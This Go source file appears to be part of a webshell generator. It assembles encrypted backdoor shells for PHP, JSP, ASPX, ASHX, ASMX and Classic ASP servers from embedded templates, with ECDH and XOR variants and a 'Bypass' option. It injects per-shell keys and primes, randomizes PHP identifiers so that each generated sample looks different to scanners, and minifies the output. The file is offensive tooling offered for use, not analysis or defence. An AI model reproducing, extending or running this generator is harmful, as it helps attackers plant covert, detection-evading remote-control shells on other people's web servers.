// templates.go 负责加载/替换模板资源（对等 Java EcdhShellTemplates + MagicShellTemplates）：
//   - ECDH v2 模板：templates/v2/*.tmpl（本包内真源）
//   - MAGIC v3 模板（4 字节 LEN）：templates/magic/*.tmpl（本包内真源）
//   - PHP ECDH 模板额外做 {{AS_XXX}} 标识符随机化（词池 = namePool，过滤 PHP 保留名）
package generator

import (
	"bytes"
	"crypto/rand"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"math/big"
	"regexp"
	"strings"
	"text/template"

	"embed"
)

//go:embed templates/v2/*.tmpl templates/magic/*.tmpl templates/magicxor/*.tmpl templates/agent/*.tmpl templates/asp/*.tmpl
var templateFS embed.FS

func readTemplate(path string) (string, error) {
	b, err := templateFS.ReadFile(path)
	if err != nil {
		return "", fmt.Errorf("模板未找到: %s", path)
	}
	return string(b), nil
}

// requireTemplate 读模板并保证非空（空模板会让生成器静默产出不可用的 shell）。
func requireTemplate(path, hint string) (string, error) {
	t, err := readTemplate(path)
	if err != nil {
		return "", err
	}
	if strings.TrimSpace(t) == "" {
		return "", fmt.Errorf("模板为空: %s —— %s", path, hint)
	}
	return t, nil
}

// ---- ECDH v2 ----

const ecdhPlaceholder = "{{HMAC_KEY_B64}}"

const ecdhHint = "当前可用模板: php-ecdh-shell.php.tmpl / jsp-ecdh-shell.jsp.tmpl / aspx-ecdh-shell.aspx.tmpl / asp-ecdh-shell.asp.tmpl"

// x25519CorePlaceholder 是 PHP ECDH 模板里注入 X25519 协商核心的位置。
const x25519CorePlaceholder = "{{X25519_CORE}}"

// normalizeX25519Impl 规范化生成时选定的 X25519 核心实现（空=default sodium）。
func normalizeX25519Impl(s string) (string, error) {
	impl := strings.ToLower(strings.TrimSpace(s))
	if impl == "" {
		impl = "sodium"
	}
	if impl != "sodium" && impl != "ladder" {
		return "", fmt.Errorf("X25519 实现只能是 sodium (PHP>=7.2) 或 ladder (纯PHP)，收到: %s", s)
	}
	return impl, nil
}

// injectX25519Core 把按目标 PHP 版本选定的核心片段内联进模板。
func injectX25519Core(t, impl string) (string, error) {
	if !strings.Contains(t, x25519CorePlaceholder) {
		return t, nil
	}
	core, err := requireTemplate("templates/v2/php-x25519-"+impl+".php.tmpl",
		"X25519 核心实现缺失: "+impl)
	if err != nil {
		return "", err
	}
	return strings.ReplaceAll(t, x25519CorePlaceholder, core), nil
}

const (
	jvmCrypto1Placeholder = "{{JVM_CRYPTO1}}"
	jvmGcmPlaceholder     = "{{JVM_GCM}}"
)

// normalizeJvmImpl 规范化 JSP 生成时选定的 JVM 核心实现（空=default java8）。
func normalizeJvmImpl(s string) (string, error) {
	impl := strings.ToLower(strings.TrimSpace(s))
	if impl == "" {
		impl = "java8"
	}
	if impl != "java8" && impl != "legacy" {
		return "", fmt.Errorf("JVM 实现只能是 java8 (Java>=8 标准库) 或 legacy (手写兼容)，收到: %s", s)
	}
	return impl, nil
}

// injectJVMCore 把按目标 Java 版本选定的核心片段内联进模板（无占位符时 no-op）。
func injectJVMCore(t, placeholder, rel string) (string, error) {
	if !strings.Contains(t, placeholder) {
		return t, nil
	}
	core, err := requireTemplate(rel, "JVM 核心实现缺失: "+rel)
	if err != nil {
		return "", err
	}
	return strings.ReplaceAll(t, placeholder, core), nil
}

// renderConditionalTemplate 渲染带 [[if .Variant]] 条件块的变体模板（ECDH/ECDH_XOR、
// JSP/Bypass、ASP MAGIC/MAGIC_XOR 内核共用同一模板文件，避免整文件复制）；
// [[ ]] 分隔符不会碰 {{AS_*}} 等占位符。
type variantTemplateData struct{ Variant bool }

func renderConditionalTemplate(path string, variant bool, hint string) (string, error) {
	raw, err := requireTemplate(path, hint)
	if err != nil {
		return "", err
	}
	tmpl, err := template.New(path).Delims("[[", "]]").Parse(raw)
	if err != nil {
		return "", fmt.Errorf("模板解析失败 %s: %w", path, err)
	}
	var buf bytes.Buffer
	if err := tmpl.Execute(&buf, variantTemplateData{Variant: variant}); err != nil {
		return "", fmt.Errorf("模板渲染失败 %s: %w", path, err)
	}
	return buf.String(), nil
}

func renderVariantTemplate(path string, variant bool) (string, error) {
	return renderConditionalTemplate(path, variant, ecdhHint)
}

// ecdhPHPVariant 生成 PHP ECDH/ECDH_XOR 壳：注入 X25519 核心、随机化标识符，再替换 HMAC key。
func ecdhPHPVariant(keyB64, impl string, xor bool) (string, error) {
	t, err := renderVariantTemplate("templates/v2/php-ecdh-shell.php.tmpl", xor)
	if err != nil {
		return "", err
	}
	t, err = injectX25519Core(t, impl)
	if err != nil {
		return "", err
	}
	t, err = randomizePHPIdentifiers(t)
	if err != nil {
		return "", err
	}
	return strings.ReplaceAll(t, ecdhPlaceholder, keyB64), nil
}

// ecdhPHP 生成 PHP ECDH shell。
func ecdhPHP(keyB64, impl string) (string, error) {
	return ecdhPHPVariant(keyB64, impl, false)
}

// ecdhXORPHP 生成 ECDH_XOR 的 PHP 壳：优先 openssl AES-GCM，缺失时用 HMAC-XOR。
func ecdhXORPHP(keyB64, impl string) (string, error) {
	return ecdhPHPVariant(keyB64, impl, true)
}

// ecdhDataPlaneFragment 返回数据面片段路径与诊断 CIPHER 值（gcm/xor）。
func ecdhDataPlaneFragment(dataPlane, lang string) (frag, cipher string) {
	if dataPlane == "xor" {
		switch lang {
		case "jsp":
			return "templates/v2/jsp-ecdh-xor.tmpl", "xor"
		case "asp":
			return "templates/v2/asp-ecdh-xor.tmpl", "xor"
		case "aspx":
			return "templates/v2/aspx-ecdh-xor.tmpl", "xor"
		}
	}
	return "", "openssl"
}

func ecdhJSPVariant(keyB64, jvmImpl, dataPlane string, bypass bool) (string, error) {
	t, err := renderVariantTemplate("templates/v2/jsp-ecdh-shell.jsp.tmpl", bypass)
	if err != nil {
		return "", err
	}
	t, err = injectJVMCore(t, jvmCrypto1Placeholder, "templates/v2/jsp-ecdh-core1-"+jvmImpl+".tmpl")
	if err != nil {
		return "", err
	}
	gcmFrag := "templates/v2/jsp-ecdh-gcm-" + jvmImpl + ".tmpl"
	cipher := "openssl"
	if dataPlane == "xor" {
		gcmFrag, cipher = ecdhDataPlaneFragment(dataPlane, "jsp")
	}
	t, err = injectJVMCore(t, jvmGcmPlaceholder, gcmFrag)
	if err != nil {
		return "", err
	}
	t = strings.ReplaceAll(t, "{{CIPHER_MODE}}", cipher)
	return strings.ReplaceAll(t, ecdhPlaceholder, keyB64), nil
}

func ecdhJSP(keyB64, jvmImpl, dataPlane string) (string, error) {
	return ecdhJSPVariant(keyB64, jvmImpl, dataPlane, false)
}

// ecdhJSPX 复用 JSP 的 ECDH 实现，只把外层模板转换成 JSP 文档（XML）语法。
func ecdhJSPX(keyB64, jvmImpl, dataPlane string) (string, error) {
	t, err := ecdhJSP(keyB64, jvmImpl, dataPlane)
	if err != nil {
		return "", err
	}
	return jspToJSPX(t)
}

func ecdhJSPBypass(keyB64, jvmImpl, dataPlane string) (string, error) {
	return ecdhJSPVariant(keyB64, jvmImpl, dataPlane, true)
}

func ecdhASPX(keyB64, dataPlane string) (string, error) {
	t, err := requireTemplate("templates/v2/aspx-ecdh-shell.aspx.tmpl", ecdhHint)
	if err != nil {
		return "", err
	}
	frag := "templates/v2/aspx-ecdh-gcm.tmpl"
	cipher := "openssl"
	if dataPlane == "xor" {
		frag, cipher = ecdhDataPlaneFragment(dataPlane, "aspx")
	}
	t, err = injectJVMCore(t, "{{ECDH_DATAPLANE}}", frag)
	if err != nil {
		return "", err
	}
	t = strings.ReplaceAll(t, "{{CIPHER_MODE}}", cipher)
	return strings.ReplaceAll(t, ecdhPlaceholder, keyB64), nil
}

// aspCryptoPlaceholder 是 ASP 模板里内联密码学内核的位置。
const aspCryptoPlaceholder = "{{ASP_CRYPTO_CORE}}"

// ecdhASP 生成 Classic ASP 的 JScript ECDH shell：替换 HMAC key 后压掉注释/空行/缩进。
// 密码学内核直接写在 JScript 模板里。
func ecdhASP(keyB64, dataPlane string) (string, error) {
	t, err := requireTemplate("templates/v2/asp-ecdh-shell.asp.tmpl", ecdhHint)
	if err != nil {
		return "", err
	}
	frag := "templates/v2/asp-ecdh-gcm.tmpl"
	cipher := "openssl"
	if dataPlane == "xor" {
		frag, cipher = ecdhDataPlaneFragment(dataPlane, "asp")
	}
	t, err = injectJVMCore(t, "{{ECDH_DATAPLANE}}", frag)
	if err != nil {
		return "", err
	}
	t = strings.ReplaceAll(t, "{{CIPHER_MODE}}", cipher)
	t = strings.ReplaceAll(t, ecdhPlaceholder, keyB64)
	return minifyJScriptASP(t), nil
}

// minifyJScriptASP 删除 // 与 /* */ 注释、空行和行首缩进。
// 字符串里的 // 与 /* 不当作注释；VBScript 桥接块里没有 ' 注释，原样保留。
func minifyJScriptASP(src string) string {
	var lines []string
	inBlock, inVBS := false, false
	for _, line := range strings.Split(src, "\n") {
		line = stripJSComments(strings.TrimRight(line, "\r"), &inBlock)
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}
		lower := strings.ToLower(line)
		if strings.HasPrefix(lower, "<script") {
			inVBS = true
		}
		if strings.HasPrefix(lower, "</script") {
			inVBS = false
		}
		// 上一行以 ; { } 结尾时，下一行可以安全地并用空格接上（VBScript 块与
		// ASP 定界符不参与合并）。
		if n := len(lines); n > 0 && !inVBS && jsLineEnds(lower, lines[n-1], line) {
			lines[n-1] += " " + line
			continue
		}
		lines = append(lines, line)
	}
	if len(lines) == 0 {
		return ""
	}
	return strings.Join(lines, "\n") + "\n"
}

// jsLineEnds 判断能否把 line 接到 prev 后面：prev 以语句/块结束符结尾、
// 当前行不是 ASP 定界符、并且合并后不超过行长度上限。
func jsLineEnds(lower, prev, line string) bool {
	if strings.HasPrefix(lower, "<%") || strings.HasPrefix(lower, "%>") || strings.HasPrefix(lower, "</script") {
		return false
	}
	if len(prev)+1+len(line) > aspFoldMaxLine {
		return false
	}
	return strings.HasSuffix(prev, ";") || strings.HasSuffix(prev, "{") || strings.HasSuffix(prev, "}")
}

// stripJSComments 去掉一行里的 JS 注释；跨行块注释用 inBlock 记录状态。
// 正则字面量（如 /\//g）里的 // 不是注释，必须在正则状态里原样复制，
// 否则 UI 生成的压缩壳会把正则截断成语法错误。
func stripJSComments(line string, inBlock *bool) string {
	var b strings.Builder
	var quote byte
	inRegex, regexClass := false, false
	var prevSig byte
	for i := 0; i < len(line); i++ {
		c := line[i]
		if *inBlock {
			if c == '*' && i+1 < len(line) && line[i+1] == '/' {
				*inBlock = false
				i++
			}
			continue
		}
		if quote != 0 {
			b.WriteByte(c)
			if c == '\\' && i+1 < len(line) {
				b.WriteByte(line[i+1])
				i++
				continue
			}
			if c == quote {
				quote = 0
			}
			continue
		}
		if inRegex {
			b.WriteByte(c)
			if c == '\\' && i+1 < len(line) {
				b.WriteByte(line[i+1])
				i++
				continue
			}
			if c == '[' {
				regexClass = true
				continue
			}
			if c == ']' {
				regexClass = false
				continue
			}
			if c == '/' && !regexClass {
				inRegex = false
				prevSig = c
			}
			continue
		}
		if c == '"' || c == '\'' {
			quote = c
			b.WriteByte(c)
			prevSig = c
			continue
		}
		if c == '/' && i+1 < len(line) {
			if line[i+1] == '/' {
				break // 行注释（正则首字符不可能是未转义的 /）
			}
			if line[i+1] == '*' {
				*inBlock = true
				i++
				continue
			}
			if jsRegexStart(prevSig) {
				inRegex = true
				regexClass = false
				b.WriteByte(c)
				prevSig = c
				continue
			}
		}
		b.WriteByte(c)
		if c != ' ' && c != '\t' {
			prevSig = c
		}
	}
	return b.String()
}

// jsRegexStart 用“前一个有效字符”判断 / 是正则起始还是除号。
func jsRegexStart(prev byte) bool {
	switch prev {
	case 0, '(', ',', '=', ':', '[', '!', '&', '|', '?', '{', '}', ';', '+', '-', '*', '%', '<', '>', '~', '^':
		return true
	}
	return false
}

// minifyASPScript 删除整行注释、行尾注释、空行与行首缩进，并把相邻的
// 纯语句（赋值 / Response.Write / Application.Lock 等）用 : 合并成一行。
// 字符串字面量里的 ' 不当作注释；行尾的续行符 _ 原样保留。
func minifyASPScript(src string) string {
	type outLine struct {
		text   string
		foldTo bool // 这一行可以和后一行用 : 合并
	}
	var out []outLine
	cont := false // 上一行以续行符 _ 结尾，当前行是表达式的尾巴
	for _, line := range strings.Split(src, "\n") {
		line = strings.TrimRight(line, "\r")
		if i := vbCommentIndex(line); i >= 0 {
			line = line[:i]
		}
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}
		if n := len(out); !cont && n > 0 && out[n-1].foldTo && aspFoldable(line) &&
			len(out[n-1].text)+1+len(line) <= aspFoldMaxLine {
			out[n-1].text += ":" + line
			cont = false
			continue
		}
		out = append(out, outLine{text: line, foldTo: !cont && aspFoldable(line)})
		cont = strings.HasSuffix(line, "_")
	}
	if len(out) == 0 {
		return ""
	}
	var b strings.Builder
	for _, l := range out {
		b.WriteString(l.text)
		b.WriteByte('\n')
	}
	return b.String()
}

// aspFoldMaxLine 远低于 VBScript 的单行长度上限，避免折叠出超长行。
const aspFoldMaxLine = 900

var aspBlockKeyword = regexp.MustCompile(`(?i)^(if|then|else|elseif|end|for|next|do|loop|while|wend|select|case|function|sub|dim|const|redim|rem|exit|on|call|class|property|with|erase|randomize)\b`)

var aspPlainStmt = []*regexp.Regexp{
	regexp.MustCompile(`^[A-Za-z_]\w*$`),
	regexp.MustCompile(`^[A-Za-z_][\w.]*\s*=`),
	regexp.MustCompile(`^Application\.(Lock|Unlock)\b`),
	regexp.MustCompile(`^Application\(`),
	regexp.MustCompile(`^Err\.(Clear|Raise)\b`),
	regexp.MustCompile(`^Response\.(Write|Clear|AddHeader|Flush|ContentType|Expires|CharSet|CodePage|Status|Buffer)\b`),
	regexp.MustCompile(`^Set\s+[A-Za-z_]\w*\s*=`),
}

// aspFoldable 只认白名单里的语句：块关键字、续行、ASP 定界符以及无括号的
// Sub 调用一律不折叠，避免改变单行 If 的语义或踩到语法歧义。
func aspFoldable(line string) bool {
	if aspBlockKeyword.MatchString(line) || strings.HasSuffix(line, "_") ||
		strings.HasPrefix(line, "%") || strings.HasPrefix(line, "<%") {
		return false
	}
	for _, re := range aspPlainStmt {
		if re.MatchString(line) {
			return true
		}
	}
	return false
}

// vbCommentIndex 返回行内第一个不在字符串字面量里的 ' 的下标（没有则 -1）。
func vbCommentIndex(line string) int {
	inStr := false
	for i := 0; i < len(line); i++ {
		switch line[i] {
		case '"':
			if inStr && i+1 < len(line) && line[i+1] == '"' {
				i++
				continue
			}
			inStr = !inStr
		case '\'':
			if !inStr {
				return i
			}
		}
	}
	return -1
}

// randomizePHPIdentifiers 扫描 {{AS_XXX}} 占位符，为每个唯一占位符分配一个业务化英文名，
// 全局替换（同一占位符多处出现替换为同名）。每次调用随机序，保证生成样本形态不同。
var phpPlaceholderRE = regexp.MustCompile(`\{\{AS_[A-Z0-9_]+\}\}`)

func randomizePHPIdentifiers(t string) (string, error) {
	matches := phpPlaceholderRE.FindAllString(t, -1)
	if len(matches) == 0 {
		return t, nil
	}
	var unique []string
	seen := map[string]bool{}
	for _, m := range matches {
		name := m[2 : len(m)-2]
		if !seen[name] {
			seen[name] = true
			unique = append(unique, name)
		}
	}
	// 去重（保持顺序）后过滤 PHP 保留名
	var pool []string
	dedup := map[string]bool{}
	for _, s := range namePool {
		if phpReservedNames[s] || dedup[s] {
			continue
		}
		dedup[s] = true
		pool = append(pool, s)
	}
	if len(pool) < len(unique) {
		return "", fmt.Errorf("词池不足：需要 %d 个名字，过滤后仅 %d 个（原始词池 %d）", len(unique), len(pool), len(namePool))
	}
	// Fisher-Yates（crypto/rand）
	for i := len(pool) - 1; i > 0; i-- {
		j, err := randInt(i + 1)
		if err != nil {
			return "", err
		}
		pool[i], pool[j] = pool[j], pool[i]
	}
	result := t
	for i, name := range unique {
		result = strings.ReplaceAll(result, "{{"+name+"}}", pool[i])
	}
	return result, nil
}

func randInt(n int) (int, error) {
	v, err := rand.Int(rand.Reader, big.NewInt(int64(n)))
	if err != nil {
		return 0, err
	}
	return int(v.Int64()), nil
}

// ---- MAGIC v3 ----

const (
	magicKeyPlaceholder      = "{{MAGIC_KEY_B64}}"
	magicPrimePlaceholder    = "{{MAGIC_PRIME_DEC}}"
	magicRootPathPlaceholder = "{{MAGIC_ROOT_PATH}}"
)

// injectDotnetCore 将 .NET 三兄弟（ASPX/ASHX/ASMX）共享的 core 片段注入薄 wrapper。
func injectDotnetCore(t, placeholder, rel, hint string) (string, error) {
	if !strings.Contains(t, placeholder) {
		return t, nil
	}
	core, err := requireTemplate(rel, hint)
	if err != nil {
		return "", err
	}
	return strings.ReplaceAll(t, placeholder, core), nil
}

// magicTemplate 生成指定语言的 MAGIC v3 shell。
//
// PHP/JSP：替换密钥 + 素数；C# 三兄弟只替换密钥（CNG P-256 换根，不再依赖 Numerics）。
// ASP：只替换密钥；密码学内核内联 SHA/HMAC/AES-CTR/X25519（X25519 换根，
// 状态只存 Application 内存，不落盘）。
// dirWord/fileWord 只用于 PHP 的临时目录/文件名（统一落盘布局）。
func magicTemplate(lang Lang, keyB64, primeDec, rootPath, dirWord, fileWord, jvmImpl, rootHex string) (string, error) {
	files := map[Lang]string{
		LangPHP:  "php-magic-shell.php.tmpl",
		LangJSP:  "jsp-magic-shell.jsp.tmpl",
		LangJSPX: "jsp-magic-shell.jsp.tmpl",
		LangASP:  "asp-magic-shell.asp.tmpl",
		LangASPX: "aspx-magic-shell.aspx.tmpl",
		LangASMX: "asmx-magic-shell.asmx.tmpl",
		LangASHX: "ashx-magic-shell.ashx.tmpl",
	}
	name, ok := files[lang]
	if !ok {
		return "", fmt.Errorf("MAGIC 暂不支持 %s (当前支持 PHP/JSP/ASPX/ASP/ASMX/ASHX)", lang)
	}
	t, err := requireTemplate("templates/magic/"+name,
		"MAGIC 模板缺失：请确认 templates/magic 下模板完整")
	if err != nil {
		return "", err
	}
	if lang == LangASPX || lang == LangASHX || lang == LangASMX {
		t, err = injectDotnetCore(t, "{{DOTNET_MAGIC_CORE}}", "templates/magic/dotnet-magic-core.tmpl", "MAGIC .NET 核心模板缺失")
		if err != nil {
			return "", err
		}
	}
	t = strings.ReplaceAll(t, magicKeyPlaceholder, keyB64)
	// PHP/JSP 模板把素数按 base64 大端字节解码（比十进制串短约 270 字节），值不变。
	// C# 三兄弟已改 CNG P-256：不再有素数参数（primeDec 恒空）。
	primeForTpl := primeDec
	if lang == LangPHP || lang == LangJSP || lang == LangJSPX {
		b64, cerr := primeDecToB64(primeDec)
		if cerr != nil {
			return "", cerr
		}
		primeForTpl = b64
	}
	t = strings.ReplaceAll(t, magicPrimePlaceholder, primeForTpl)
	t = strings.ReplaceAll(t, magicRootPathPlaceholder, rootPath)
	// ASP 分支已改 X25519 换根：不再有链根常量/副文件占位需要替换
	//（rootPath/rootHex 参数保留仅为与非 ASP 分支共用签名，ASP 侧恒为空）。
	t = strings.ReplaceAll(t, "{{MAGIC_DIR_WORD}}", dirWord)
	t = strings.ReplaceAll(t, "{{MAGIC_FILE_WORD}}", fileWord)
	if lang == LangASP {
		t, err = injectASPCryptoCoreMagic(t)
		if err != nil {
			return "", err
		}
	}
	if lang == LangJSP || lang == LangJSPX {
		t, err = injectJVMCore(t, jvmCrypto1Placeholder, "templates/magic/jsp-magic-core1-"+jvmImpl+".tmpl")
		if err != nil {
			return "", err
		}
	}
	if lang == LangJSPX {
		t, err = jspToJSPX(t)
		if err != nil {
			return "", err
		}
	}
	return t, nil
}

// ---- MAGIC_XOR ----

const (
	magicxorKeyPlaceholder      = "{{MAGICXOR_KEY_B64}}"
	magicxorPrimePlaceholder    = "{{MAGICXOR_PRIME_DEC}}"
	magicxorRootPathPlaceholder = "{{MAGICXOR_ROOT_PATH}}"
)

// magicxorTemplate 生成指定语言的 MAGIC_XOR shell。
// 非 ASP：密钥 + 素数；ASP：只嵌密钥（X25519 换根在壳内梯子实现，不落盘）。
// dirWord/fileWord 只用于 PHP 的临时目录/文件名（统一落盘布局）。
func magicxorTemplate(lang Lang, keyB64, primeDec, rootPath, dirWord, fileWord, jvmImpl, rootHex string) (string, error) {
	files := map[Lang]string{
		LangPHP:  "php-magicxor-shell.php.tmpl",
		LangJSP:  "jsp-magicxor-shell.jsp.tmpl",
		LangJSPX: "jsp-magicxor-shell.jsp.tmpl",
		LangASP:  "asp-magicxor-shell.asp.tmpl",
		LangASPX: "aspx-magicxor-shell.aspx.tmpl",
		LangASMX: "asmx-magicxor-shell.asmx.tmpl",
		LangASHX: "ashx-magicxor-shell.ashx.tmpl",
	}
	name, ok := files[lang]
	if !ok {
		return "", fmt.Errorf("MAGIC_XOR 暂不支持 %s (当前支持 PHP/JSP/ASPX/ASP/ASMX/ASHX)", lang)
	}
	t, err := requireTemplate("templates/magicxor/"+name,
		"MAGIC_XOR 模板缺失：请确认 templates/magicxor 下模板完整")
	if err != nil {
		return "", err
	}
	if lang == LangASPX || lang == LangASHX || lang == LangASMX {
		t, err = injectDotnetCore(t, "{{DOTNET_MAGICXOR_CORE}}", "templates/magicxor/dotnet-magicxor-core.tmpl", "MAGIC_XOR .NET 核心模板缺失")
		if err != nil {
			return "", err
		}
	}
	t = strings.ReplaceAll(t, magicxorKeyPlaceholder, keyB64)
	primeForTpl := primeDec
	if lang == LangPHP || lang == LangJSP || lang == LangJSPX {
		b64, cerr := primeDecToB64(primeDec)
		if cerr != nil {
			return "", cerr
		}
		primeForTpl = b64
	}
	t = strings.ReplaceAll(t, magicxorPrimePlaceholder, primeForTpl)
	t = strings.ReplaceAll(t, magicxorRootPathPlaceholder, rootPath)
	// ASP 分支已改 X25519 换根：不再有链根常量/副文件占位需要替换
	//（rootPath/rootHex 参数保留仅为与非 ASP 分支共用签名，ASP 侧恒为空）。
	t = strings.ReplaceAll(t, "{{MAGICXOR_DIR_WORD}}", dirWord)
	t = strings.ReplaceAll(t, "{{MAGICXOR_FILE_WORD}}", fileWord)
	if lang == LangJSP || lang == LangJSPX {
		t, err = injectJVMCore(t, jvmCrypto1Placeholder, "templates/magicxor/jsp-magicxor-core1-"+jvmImpl+".tmpl")
		if err != nil {
			return "", err
		}
	}
	if lang == LangASP {
		t, err = injectASPCryptoCoreMagicXor(t)
		if err != nil {
			return "", err
		}
		t = minifyASPScript(t)
	} else if lang == LangASPX || lang == LangASHX || lang == LangASMX {
		// C#：删空行/整行注释 + 行首缩进（逐字字符串感知）。
		t = compactCSharpShellSource(t)
	} else {
		// 只删空行和整行 // 注释，保留缩进与结构（密钥注释在生成器外层追加，不受影响）。
		t = compactShellSource(t)
	}
	if lang == LangJSPX {
		t, err = jspToJSPX(t)
		if err != nil {
			return "", err
		}
	}
	return t, nil
}

// compactShellSource 删除空行和整行 // 注释（PHP/JSP/C# 模板通用）。
func compactShellSource(src string) string {
	var b strings.Builder
	for _, line := range strings.Split(src, "\n") {
		line = strings.TrimRight(line, "\r")
		if t := strings.TrimSpace(line); t == "" || strings.HasPrefix(t, "//") {
			continue
		}
		b.WriteString(line)
		b.WriteByte('\n')
	}
	return b.String()
}

// magicxorASPCryptoCore 返回不含 AES 的 VBScript 内核（SHA-256 / HMAC 密钥流 /
// base64 / random / X25519；共用片段见 templates/asp/asp-crypto-shared.vbs.tmpl）。
func magicxorASPCryptoCore() (string, error) {
	return renderConditionalTemplate("templates/asp/asp-crypto-shared.vbs.tmpl", true,
		"ASP MAGIC_XOR 内核缺失：请确认 templates/asp/asp-crypto-shared.vbs.tmpl 存在且非空")
}

func injectASPCryptoCoreMagicXor(t string) (string, error) {
	if !strings.Contains(t, aspCryptoPlaceholder) {
		return t, nil
	}
	core, err := magicxorASPCryptoCore()
	if err != nil {
		return "", err
	}
	return strings.ReplaceAll(t, aspCryptoPlaceholder, core), nil
}

// magicPrimeBits 是随机素数默认位数（测试可降低以加速；生产固定 2048）。
var magicPrimeBits = 2048

// jspMagicPrimeBits 是 JSP/JSPX 的 MAGIC/MAGIC_XOR 素数位数：壳内 prime 行过长
// （2048 位十进制 617 字符/base64 344 字符）不好复制输入，故 JSP 固定用 1024 位
// （十进制 309 字符/base64 172 字符）。降级面：1024 位有限域 DLP 对定向国家级
// 预计算可破，但本项目每壳唯一素数使预计算无法复用；其余语言保持 2048 位不变。
const jspMagicPrimeBits = 1024

// magicPrimeBitsFor 按语言返回 DH 素数位数。
func magicPrimeBitsFor(lang Lang) int {
	if lang == LangJSP || lang == LangJSPX {
		return jspMagicPrimeBits
	}
	return magicPrimeBits
}

// primeDecToB64 把十进制素数串转成大端字节 base64（JSP 模板内嵌用，比十进制短约 270 字节）。
func primeDecToB64(dec string) (string, error) {
	n, ok := new(big.Int).SetString(dec, 10)
	if !ok {
		return "", fmt.Errorf("素数十进制串非法: %.32s...", dec)
	}
	return base64.StdEncoding.EncodeToString(n.Bytes()), nil
}

// randomMagicPrimeBits 生成每壳不同的指定位数素数，返回 hex（客户端用）与十进制（壳内常量）。
func randomMagicPrimeBits(bits int) (hexStr, dec string, err error) {
	if bits < 256 {
		bits = 256
	}
	p, err := rand.Prime(rand.Reader, bits)
	if err != nil {
		return "", "", fmt.Errorf("生成 MAGIC 素数失败: %w", err)
	}
	size := (bits + 7) / 8
	hexStr = hex.EncodeToString(p.FillBytes(make([]byte, size)))
	return hexStr, p.Text(10), nil
}

// randomPathWord 从 namePool 取一个纯字母单词，用作落盘目录/文件名。
func randomPathWord() (string, error) {
	i, err := randInt(len(namePool))
	if err != nil {
		return "", fmt.Errorf("生成随机路径词失败: %w", err)
	}
	return namePool[i], nil
}

// ---- ASP 密码学内核（MAGIC 精简版） ----

// magicASPCryptoCore 返回 VBScript 内核（SHA-256 / HMAC-SHA256 /
// AES-256-CTR / base64 / random / X25519），供 ASP 的 X25519 换根分支内联；
// 共用片段见 templates/asp/asp-crypto-shared.vbs.tmpl。
func magicASPCryptoCore() (string, error) {
	return renderConditionalTemplate("templates/asp/asp-crypto-shared.vbs.tmpl", false,
		"ASP MAGIC 内核缺失：请确认 templates/asp/asp-crypto-shared.vbs.tmpl 存在且非空")
}

func injectASPCryptoCoreMagic(t string) (string, error) {
	if !strings.Contains(t, aspCryptoPlaceholder) {
		return t, nil
	}
	core, err := magicASPCryptoCore()
	if err != nil {
		return "", err
	}
	return strings.ReplaceAll(t, aspCryptoPlaceholder, core), nil
}

// randomKeyB64 32 字节随机密钥的 base64（HMAC key / MAGIC master key）。
func randomKeyB64() (string, error) {
	buf := make([]byte, 32)
	if _, err := rand.Read(buf); err != nil {
		return "", err
	}
	return ecdhB64(buf), nil
}
